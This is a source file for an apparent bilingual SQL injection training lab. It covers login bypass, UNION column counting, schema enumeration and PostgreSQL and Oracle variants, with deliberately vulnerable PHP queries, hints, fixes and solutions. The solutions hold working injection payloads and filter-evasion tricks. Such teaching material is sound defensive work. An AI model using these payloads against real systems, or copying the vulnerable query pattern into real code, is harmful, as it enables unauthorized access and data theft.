/* Sesión 2 · UNION: de controlar la consulta a leer otra tabla. */
import { esc, L } from '../util.js';
import { money, filters } from '../kit.js';

const err400 = (c, m) => ({ status: 400, body: c.page('400', `<h1>400</h1><p class="err">${m}</p>`) });

/* ---------- 2.1 acceso ---------- */
const login = {
  id: 's02-acceso', t: L('Saltarse un formulario de acceso', 'Bypassing a login form'), kind: 'logic', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 1,
  brief: L('Un panel interno comprueba usuario y contraseña con una consulta concatenada. No conoces ninguna contraseña. Entra como «admin».', 'An internal panel checks username and password with a concatenated query. You know no passwords. Log in as "admin".'),
  goal: { u: L('Entra como admin sin conocer su contraseña.', 'Log in as admin without knowing the password.'), r: L('Ahora se eliminan los marcadores de comentario y el panel exige que la consulta devuelva exactamente una fila. Entra como admin.', 'Comment markers are now stripped and the panel requires the query to return exactly one row. Log in as admin.') },
  hints: [L('La consulta tiene dos condiciones unidas por AND. Si consigues que la segunda desaparezca, sobra la contraseña.', 'The query has two conditions joined by AND. If you make the second one disappear, the password is irrelevant.'), L('Cierra la cadena del usuario y comenta el resto. En MySQL, «--» necesita un espacio detrás.', 'Close the username string and comment out the rest. In MySQL, "--" needs a trailing space.'), L('Sin comentarios, juega con la precedencia: AND se evalúa antes que OR. Una condición OR que solo cumpla admin devuelve una única fila y deja la última comilla cerrada.', 'Without comments, use precedence: AND binds tighter than OR. An OR condition only admin satisfies returns a single row and leaves the final quote balanced.')],
  why: L('Los dos valores se pegan dentro del texto de la consulta, así que una comilla termina el dato y lo que sigue pasa a ser SQL. El servidor nunca compara la contraseña: pregunta a la base de datos algo que has escrito tú.', 'Both values are pasted into the query text, so a quote ends the data and whatever follows becomes SQL. The server never compares the password: it asks the database a question you wrote.'),
  fix: L('Consulta preparada para buscar al usuario y verificación del hash en el código (password_verify, bcrypt, Argon2). Nunca compares la contraseña dentro del WHERE.', 'Use a prepared statement to fetch the user and verify the hash in code (password_verify, bcrypt, Argon2). Never compare the password inside the WHERE.'),
  code: { u: `$q = "SELECT login, rol FROM usuarios
      WHERE login = '$usuario' AND clave = '$clave'";
$r = $db->query($q);
if ($r->num_rows > 0) entrar($r->fetch_assoc());`, r: `$usuario = str_replace(['--', '#', '/*'], '', $usuario);
$clave   = str_replace(['--', '#', '/*'], '', $clave);
$q = "SELECT login, rol FROM usuarios
      WHERE login = '$usuario' AND clave = '$clave'";
if ($db->query($q)->num_rows === 1) entrar(...);`, s: '' },
  ref: { u: "usuario = admin'-- -\nclave   = x\n\n→ WHERE login = 'admin'-- -' AND clave = 'x'", r: "usuario = x\nclave   = ' OR login='admin\n\n→ WHERE login='x' AND clave='' OR login='admin'\n  (AND primero, OR después: solo cumple la fila de admin)" },
  site: {
    host: 'panel.lab', dbms: 'mysql', title: 'Panel Interno', nav: [['/', 'Inicio'], ['/acceso', 'Acceso']],
    db: () => ({ tables: [{ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT, rol TEXT', rows: [[1, 'lucia', 'kP3-azul-91', 'soporte'], [2, 'admin', 'Zx81!nadie-la-sabe', 'admin'], [3, 'mateo', 'mateo-2024', 'ventas']] }] }),
    pages: {
      '/': c => c.page('Inicio', '<h1>Panel Interno</h1><p>Solo personal autorizado. <a href="/acceso">Entrar</a></p>'),
      '/acceso': c => {
        const form = '<form method="POST" action="/acceso"><label>Usuario <input name="usuario"></label><label>Contraseña <input name="clave" type="password"></label><button>Entrar</button></form>';
        if (c.req.method !== 'POST') return c.page('Acceso', '<h1>Acceso</h1>' + form);
        let u = c.post('usuario') ?? '', p = c.post('clave') ?? '';
        if (c.level === 'r') { u = filters.comments(u); p = filters.comments(p); }
        const r = c.q(`SELECT login, rol FROM usuarios WHERE login = '${u}' AND clave = '${p}'`);
        if (!r.ok) return c.page('Acceso', c.dbError(r) + form);
        if (!r.rows.length || (c.level === 'r' && r.rows.length !== 1)) return c.page('Acceso', `<h1>Credenciales no válidas</h1>${r.rows.length > 1 ? '<p class="err">Resultado ambiguo: se esperaba un único usuario.</p>' : ''}${form}`);
        const [who, rol] = r.rows[0];
        return c.page('Panel', `<h1>Hola, ${esc(who)}</h1><p>Rol: ${esc(rol)}</p>${rol === 'admin' && who === 'admin' ? `<p>Nota del administrador: <code>${c.site.F}</code></p>` : '<p class="muted">Tu rol no tiene notas.</p>'}`);
      },
    },
  },
  start: { u: 'GET /acceso HTTP/1.1', r: 'GET /acceso HTTP/1.1' },
  solve: { u: h => h.post('/acceso', { usuario: "admin'-- -", clave: 'x' }), r: h => h.post('/acceso', { usuario: 'x', clave: "' OR login='admin" }) },
};

/* ---------- 2.2 columnas ---------- */
const columnas = {
  id: 's02-columnas', t: L('Contar columnas y encontrar la visible', 'Counting columns and finding the visible one'), kind: 'union', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 1,
  brief: L('El catálogo filtra por categoría. En la misma base de datos hay una tabla «secretos» con una columna «valor». Haz que el catálogo la enseñe.', 'The catalogue filters by category. The same database holds a table "secretos" with a column "valor". Make the catalogue display it.'),
  goal: { u: L('Averigua cuántas columnas devuelve la consulta, cuál acepta texto en pantalla y lee secretos.valor.', 'Find out how many columns the query returns, which one shows text, and read secretos.valor.'), r: L('Los marcadores de comentario se eliminan: tu consulta tiene que encajar con lo que el servidor escribe detrás.', 'Comment markers are stripped: your query must fit whatever the server appends after it.') },
  hints: [L('ORDER BY 1, ORDER BY 2… hasta que falle te dice el número de columnas. También sirve UNION SELECT NULL,NULL,…', 'ORDER BY 1, ORDER BY 2… until it fails gives you the column count. UNION SELECT NULL,NULL,… works too.'), L('Pon un texto distinto en cada posición del UNION y mira cuál aparece en la página.', 'Put a different text in each UNION position and see which one shows up on the page.'), L('Detrás de tu dato el servidor añade «\' AND publicado=1». Termina tu SELECT con un FROM que sí tenga esa columna y mete el secreto en una subconsulta.', 'After your input the server appends "\' AND publicado=1". End your SELECT with a FROM that does have that column and place the secret in a subquery.')],
  why: L('UNION pega las filas de una segunda consulta a las de la primera. Solo exige el mismo número de columnas (y, según el motor, tipos compatibles). La página pinta todas las filas sin saber de cuál vienen.', 'UNION appends the rows of a second query to the first. It only requires the same column count (and, depending on the engine, compatible types). The page renders every row without knowing where it came from.'),
  fix: L('Parámetro enlazado para la categoría. Como segunda capa, el usuario de la web no debería tener SELECT sobre tablas que la web no usa.', 'Bind the category as a parameter. As a second layer, the web account should not have SELECT on tables the site does not use.'),
  code: { u: `$q = "SELECT id, nombre, precio FROM productos
      WHERE categoria = '$cat' AND publicado = 1";`, r: `$cat = str_replace(['--', '#', '/*'], '', $_GET['cat']);
$q = "SELECT id, nombre, precio FROM productos
      WHERE categoria = '$cat' AND publicado = 1";`, s: '' },
  ref: { u: "cat=' ORDER BY 3-- -   → bien\ncat=' ORDER BY 4-- -   → error: son 3 columnas\ncat=' UNION SELECT 1,valor,3 FROM secretos-- -", r: "cat=' UNION SELECT 1,(SELECT valor FROM secretos),3 FROM productos WHERE '1'='1\n\n→ … FROM productos WHERE '1'='1' AND publicado = 1" },
  site: {
    host: 'tienda.lab', dbms: 'mysql', title: 'Ferretería Lince', nav: [['/catalogo?cat=herramientas', 'Herramientas'], ['/catalogo?cat=jardin', 'Jardín'], ['/catalogo?cat=cocina', 'Cocina']],
    db: F => ({ tables: [
      { name: 'productos', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, precio REAL, categoria TEXT, publicado INTEGER', rows: [[1, 'Taladro X200', 89.9, 'herramientas', 1], [2, 'Set de destornilladores', 19.5, 'herramientas', 1], [3, 'Manguera 15 m', 24.9, 'jardin', 1], [4, 'Sartén de hierro', 34, 'cocina', 1], [5, 'Prototipo sin anunciar', 0, 'herramientas', 0]] },
      { name: 'secretos', cols: 'id INTEGER PRIMARY KEY, valor TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/catalogo?cat=herramientas'),
      '/catalogo': c => {
        let cat = c.get('cat') ?? 'herramientas'; if (c.level === 'r') cat = filters.comments(cat);
        const r = c.q(`SELECT id, nombre, precio FROM productos WHERE categoria = '${cat}' AND publicado = 1`);
        if (!r.ok) return c.page('Catálogo', c.dbError(r));
        return c.page('Catálogo', `<h1>Catálogo</h1>${r.rows.length ? r.rows.map(x => `<article class="card"><h3>${esc(x[1])}</h3><p class="price">${money(x[2])}</p></article>`).join('') : '<p>No hay productos en esta categoría.</p>'}`);
      },
    },
  },
  start: { u: 'GET /catalogo?cat=herramientas HTTP/1.1', r: 'GET /catalogo?cat=herramientas HTTP/1.1' },
  solve: { u: h => h.get('/catalogo', { cat: "' UNION SELECT 1,valor,3 FROM secretos-- -" }), r: h => h.get('/catalogo', { cat: "' UNION SELECT 1,(SELECT valor FROM secretos),3 FROM productos WHERE '1'='1" }) },
};

/* ---------- 2.3 esquema ---------- */
const esquema = {
  id: 's02-esquema', t: L('Descubrir el esquema con information_schema', 'Mapping the schema with information_schema'), kind: 'union', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('La ficha de producto muestra una sola fila. La bandera está en una tabla cuyo nombre no puedes adivinar: pregúntaselo a la propia base de datos.', 'The product page shows a single row. The flag sits in a table whose name you cannot guess: ask the database itself.'),
  goal: { u: L('Lista tablas y columnas con information_schema y lee la bandera.', 'List tables and columns through information_schema and read the flag.'), r: L('El servidor elimina todas las comillas simples y dobles. Haz lo mismo sin escribir ninguna.', 'The server strips every single and double quote. Do the same without typing any.') },
  hints: [L('La página solo pinta la primera fila. Si el id original no existe (por ejemplo, -1), la primera fila será la tuya.', 'The page only renders the first row. If the original id does not exist (say, -1), the first row is yours.'), L('information_schema.tables y .columns, filtrando por table_schema=database(). GROUP_CONCAT lo junta todo en una fila.', 'information_schema.tables and .columns, filtered by table_schema=database(). GROUP_CONCAT squeezes everything into one row.'), L('Sin comillas, MySQL acepta literales hexadecimales: 0x61 es \'a\'. El Decoder convierte texto a hexadecimal.', 'Without quotes, MySQL accepts hex literals: 0x61 is \'a\'. The Decoder turns text into hex.')],
  why: L('Todos los motores describen sus propias tablas en un catálogo que cualquier usuario puede leer para los objetos a los que tiene acceso. Con un UNION, el nombre de una tabla deja de ser un secreto.', 'Every engine describes its own tables in a catalogue that any user can read for the objects they can access. With a UNION, a table name is no secret.'),
  fix: L('Parametriza el id. Ocultar o cambiar los nombres de las tablas no protege nada, y quitar comillas tampoco: en un contexto numérico no hacen falta.', 'Parameterise the id. Obscuring table names protects nothing, and neither does stripping quotes: a numeric context does not need them.'),
  code: { u: `$q = "SELECT nombre, descripcion FROM productos
      WHERE id = " . $_GET['id'];
$fila = $db->query($q)->fetch_row();  // solo la primera`, r: `$id = str_replace(["'", '"'], '', $_GET['id']);
$q = "SELECT nombre, descripcion FROM productos
      WHERE id = " . $id;`, s: '' },
  ref: { u: "id=-1 UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()\nid=-1 UNION SELECT group_concat(column_name),2 FROM information_schema.columns WHERE table_name='zq_boveda_81'\nid=-1 UNION SELECT contenido,2 FROM zq_boveda_81", r: "0x7a715f626f766564615f3831 = 'zq_boveda_81'\nid=-1 UNION SELECT group_concat(column_name),2 FROM information_schema.columns WHERE table_name=0x7a715f626f766564615f3831\nid=-1 UNION SELECT contenido,2 FROM zq_boveda_81" },
  site: {
    host: 'almacen.lab', dbms: 'mysql', dbName: 'almacen', title: 'Almacén Norte', nav: [['/producto?id=1', 'Producto 1'], ['/producto?id=2', 'Producto 2']],
    db: F => ({ tables: [
      { name: 'productos', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, descripcion TEXT', rows: [[1, 'Estantería modular', 'Cinco baldas, 180 cm.'], [2, 'Carretilla plegable', 'Hasta 120 kg.']] },
      { name: 'empleados', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, turno TEXT', rows: [[1, 'Irene', 'mañana'], [2, 'Hugo', 'noche']] },
      { name: 'zq_boveda_81', cols: 'id INTEGER PRIMARY KEY, contenido TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/producto?id=1'),
      '/producto': c => {
        let id = c.get('id') ?? '1'; if (c.level === 'r') id = id.replace(/['"]/g, '');
        const r = c.q(`SELECT nombre, descripcion FROM productos WHERE id = ${id}`);
        if (!r.ok) return c.page('Producto', c.dbError(r));
        return c.page('Producto', r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>${esc(r.rows[0][1])}</p>` : '<h1>Producto no encontrado</h1>');
      },
    },
  },
  start: { u: 'GET /producto?id=1 HTTP/1.1', r: 'GET /producto?id=1 HTTP/1.1' },
  solve: {
    u: h => { h.has(h.get('/producto', { id: '-1 UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()' }), 'zq_boveda_81'); h.has(h.get('/producto', { id: "-1 UNION SELECT group_concat(column_name),2 FROM information_schema.columns WHERE table_name='zq_boveda_81'" }), 'contenido'); return h.get('/producto', { id: '-1 UNION SELECT contenido,2 FROM zq_boveda_81' }); },
    r: h => { h.has(h.get('/producto', { id: '-1 UNION SELECT group_concat(column_name),2 FROM information_schema.columns WHERE table_name=0x7a715f626f766564615f3831' }), 'contenido'); return h.get('/producto', { id: '-1 UNION SELECT contenido,2 FROM zq_boveda_81' }); },
  },
};

/* ---------- 2.4 PostgreSQL ---------- */
const tipos = {
  id: 's02-tipos', t: L('PostgreSQL: tipos estrictos y un solo hueco', 'PostgreSQL: strict types and a single slot'), kind: 'union', ctx: 'postgres', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('Un portal de noticias sobre PostgreSQL. La consulta devuelve tres columnas, pero la página solo pinta el título de la primera fila. Lee la contraseña de «admin» en la tabla usuarios(login, clave).', 'A news site on PostgreSQL. The query returns three columns but the page only renders the title of the first row. Read the password of "admin" from usuarios(login, clave).'),
  goal: { u: L('Respeta los tipos de cada columna y saca login y clave juntos por el único hueco visible.', 'Match each column type and pull login and clave together through the only visible slot.'), r: L('El servidor rechaza cualquier espacio en blanco y las comillas simples.', 'The server rejects any whitespace and single quotes.') },
  hints: [L('En PostgreSQL, UNION SELECT 1,2,3 falla si la segunda columna es texto. NULL encaja con cualquier tipo.', 'In PostgreSQL, UNION SELECT 1,2,3 fails if the second column is text. NULL fits any type.'), L('Un solo hueco basta: concatena con ||, por ejemplo login||\':\'||clave.', 'One slot is enough: concatenate with ||, for example login||\':\'||clave.'), L('Un comentario /**/ separa palabras igual que un espacio, y PostgreSQL admite cadenas entre $$dólares$$.', 'A /**/ comment separates words just like a space, and PostgreSQL accepts $$dollar-quoted$$ strings.')],
  why: L('PostgreSQL no convierte tipos en silencio: cada columna del UNION debe ser compatible con la original. Eso complica el ataque, no lo impide, porque NULL es compatible con todo.', 'PostgreSQL does not silently convert types: each UNION column must be compatible with the original. That complicates the attack but does not stop it, because NULL is compatible with everything.'),
  fix: L('Parámetro enlazado con tipo ($1::int). Bloquear espacios o comillas solo obliga a escribir la misma consulta con otra puntuación.', 'A typed bound parameter ($1::int). Blocking spaces or quotes only forces the same query to be written with different punctuation.'),
  code: { u: `$r = pg_query($db, "SELECT id, titulo, visitas FROM noticias
                    WHERE id = " . $_GET['id']);
echo pg_fetch_row($r)[1];`, r: `if (preg_match("/[\\s']/", $_GET['id'])) http_response_code(400);
$r = pg_query($db, "SELECT id, titulo, visitas FROM noticias
                    WHERE id = " . $_GET['id']);`, s: '' },
  ref: { u: "id=0 UNION SELECT NULL,login||':'||clave,NULL FROM usuarios WHERE login='admin'", r: "id=0/**/UNION/**/SELECT/**/NULL,login||$$:$$||clave,NULL/**/FROM/**/usuarios/**/WHERE/**/login=$$admin$$" },
  site: {
    host: 'noticias.lab', dbms: 'postgres', dbName: 'noticias', title: 'El Faro Digital', nav: [['/noticia?id=1', 'Portada'], ['/noticia?id=2', 'Puerto']],
    db: F => ({ tables: [{ name: 'noticias', cols: 'id INTEGER PRIMARY KEY, titulo TEXT, visitas INTEGER', rows: [[1, 'El puerto amplía su horario', 310], [2, 'Nueva línea de autobús', 122]] }, { name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT', rows: [[1, 'redaccion', 'tinta-fresca'], [2, 'admin', F]] }] }),
    pages: {
      '/': c => c.redirect('/noticia?id=1'),
      '/noticia': c => {
        const id = c.get('id') ?? '1'; if (c.level === 'r' && /[\s']/.test(id)) return err400(c, 'Carácter no permitido.');
        const r = c.q(`SELECT id, titulo, visitas FROM noticias WHERE id = ${id}`, { typeHint: ['int', 'text', 'int'] });
        if (!r.ok) return c.page('Noticia', c.dbError(r));
        return c.page('Noticia', r.rows.length ? `<h1>${esc(r.rows[0][1])}</h1><p class="muted">Redacción de El Faro</p>` : '<h1>Noticia no encontrada</h1>');
      },
    },
  },
  start: { u: 'GET /noticia?id=1 HTTP/1.1', r: 'GET /noticia?id=1 HTTP/1.1' },
  solve: { u: h => h.get('/noticia', { id: "0 UNION SELECT NULL,login||':'||clave,NULL FROM usuarios WHERE login='admin'" }), r: h => h.get('/noticia', { id: '0/**/UNION/**/SELECT/**/NULL,login||$$:$$||clave,NULL/**/FROM/**/usuarios/**/WHERE/**/login=$$admin$$' }) },
};

/* ---------- 2.5 Oracle ---------- */
const oracle = {
  id: 's02-oracle', t: L('Oracle: FROM dual y all_tables', 'Oracle: FROM dual and all_tables'), kind: 'union', ctx: 'oracle', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('Un directorio de empleados sobre Oracle. Aquí no hay information_schema, no existe LIMIT y todo SELECT necesita un FROM.', 'An employee directory on Oracle. There is no information_schema here, no LIMIT, and every SELECT needs a FROM.'),
  goal: { u: L('Encuentra la tabla de nóminas en all_tables y lee la bandera.', 'Find the payroll table in all_tables and read the flag.'), r: L('El servidor borra las palabras UNION y SELECT, en cualquier combinación de mayúsculas, con una sola pasada.', 'The server deletes the words UNION and SELECT, in any letter case, in a single pass.') },
  hints: [L('SELECT 1 da ORA-00923. Usa SELECT 1 FROM dual.', 'SELECT 1 gives ORA-00923. Use SELECT 1 FROM dual.'), L('Los nombres del catálogo de Oracle están en mayúsculas: all_tables (table_name) y all_tab_columns (column_name).', 'Names in the Oracle catalogue are upper case: all_tables (table_name) and all_tab_columns (column_name).'), L('Si el filtro borra una palabra una sola vez, ¿qué queda al escribirla dentro de sí misma? UNUNIONION.', 'If the filter deletes a word only once, what is left when you nest it inside itself? UNUNIONION.')],
  why: L('Cada motor tiene su dialecto, pero la vulnerabilidad es la misma. Reemplazar palabras prohibidas en una pasada crea la palabra que querías evitar cuando está anidada.', 'Each engine has its own dialect, but the vulnerability is the same. Replacing banned words in a single pass creates the very word you wanted to avoid when it is nested.'),
  fix: L('Variables de enlace (:depto). No «limpies» la entrada borrando palabras: o la aceptas como dato o la rechazas.', 'Bind variables (:depto). Do not "clean" input by deleting words: either accept it as data or reject it.'),
  code: { u: `$s = oci_parse($c, "SELECT nombre, puesto FROM empleados
                     WHERE depto = '" . $_GET['depto'] . "'");
oci_execute($s);`, r: `$d = preg_replace('/union|select/i', '', $_GET['depto']);
$s = oci_parse($c, "SELECT nombre, puesto FROM empleados
                     WHERE depto = '$d'");`, s: '' },
  ref: { u: "depto=' UNION SELECT table_name,NULL FROM all_tables--\ndepto=' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='NOMINAS_2026'--\ndepto=' UNION SELECT nota,NULL FROM nominas_2026--", r: "depto=' UNUNIONION SELSELECTECT nota,NULL FROM nominas_2026--" },
  site: {
    host: 'rrhh.lab', dbms: 'oracle', title: 'Directorio de RR. HH.', nav: [['/empleados?depto=Ventas', 'Ventas'], ['/empleados?depto=Sistemas', 'Sistemas']],
    db: F => ({ tables: [{ name: 'empleados', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, puesto TEXT, depto TEXT', rows: [[1, 'Noa Vidal', 'Comercial', 'Ventas'], [2, 'Iker Sanz', 'Administrador', 'Sistemas'], [3, 'Olga Ruiz', 'Comercial', 'Ventas']] }, { name: 'nominas_2026', cols: 'id INTEGER PRIMARY KEY, importe INTEGER, nota TEXT', rows: [[1, 2100, F]] }] }),
    pages: {
      '/': c => c.redirect('/empleados?depto=Ventas'),
      '/empleados': c => {
        let d = c.get('depto') ?? 'Ventas'; if (c.level === 'r') d = filters.keywords(d);
        const r = c.q(`SELECT nombre, puesto FROM empleados WHERE depto = '${d}'`, { typeHint: ['text', 'text'] });
        if (!r.ok) return c.page('Empleados', c.dbError(r));
        return c.page('Empleados', `<h1>Empleados</h1>${r.rows.length ? c.table(['Nombre', 'Puesto'], r.rows) : '<p>Departamento vacío.</p>'}`);
      },
    },
  },
  start: { u: 'GET /empleados?depto=Ventas HTTP/1.1', r: 'GET /empleados?depto=Ventas HTTP/1.1' },
  solve: {
    u: h => { h.has(h.get('/empleados', { depto: "' UNION SELECT table_name,NULL FROM all_tables--" }), 'NOMINAS_2026'); h.has(h.get('/empleados', { depto: "' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='NOMINAS_2026'--" }), 'NOTA'); return h.get('/empleados', { depto: "' UNION SELECT nota,NULL FROM nominas_2026--" }); },
    r: h => h.get('/empleados', { depto: "' UNUNIONION SELSELECTECT nota,NULL FROM nominas_2026--" }),
  },
};

export const SESSION_02 = {
  id: 's02', icon: 'layers', mins: 90,
  title: L('UNION: leer otras tablas', 'UNION: reading other tables'), goal: L('Pasa de romper una consulta a controlarla: salta un acceso, cuenta columnas, descubre el esquema y lee tablas ajenas en MySQL, PostgreSQL y Oracle.', 'Go from breaking a query to controlling it: bypass a login, count columns, map the schema and read other tables on MySQL, PostgreSQL and Oracle.'),
  theory: [
    L('Primero, encaja: averigua si estás dentro de comillas o en un número, cierra lo que esté abierto y neutraliza lo que venga detrás (con un comentario o dejando la sintaxis equilibrada).', 'First, fit in: work out whether you are inside quotes or in a number, close what is open and neutralise what follows (with a comment or by leaving the syntax balanced).'),
    L('Después, cuenta: UNION exige el mismo número de columnas. ORDER BY n o UNION SELECT NULL,… te lo dicen. Luego busca qué columna se ve en pantalla.', 'Then count: UNION requires the same number of columns. ORDER BY n or UNION SELECT NULL,… tells you. Next, find which column is visible.'),
    L('Por último, pregunta: information_schema (MySQL, PostgreSQL, SQL Server) o all_tables y all_tab_columns (Oracle) describen todas las tablas. Con el nombre en la mano, léelas.', 'Finally, ask: information_schema (MySQL, PostgreSQL, SQL Server) or all_tables and all_tab_columns (Oracle) describe every table. Once you have the name, read it.'),
  ],
  wstg: ['INPV-05'], res: ['wstg-sqli', 'ps-union', 'ps-cheat'],
  steps: [L('Identificar el contexto: numérico, entre comillas, entre paréntesis', 'Identify the context: numeric, quoted, parenthesised'), L('Contar columnas con ORDER BY o NULL', 'Count columns with ORDER BY or NULL'), L('Localizar una columna visible que admita texto', 'Find a visible column that accepts text'), L('Identificar motor, versión, usuario y base de datos', 'Identify engine, version, user and database'), L('Listar tablas y columnas del catálogo', 'List tables and columns from the catalogue'), L('Extraer la mínima evidencia necesaria para el informe', 'Extract the minimum evidence the report needs')],
  ch: [login, columnas, esquema, tipos, oracle],
};
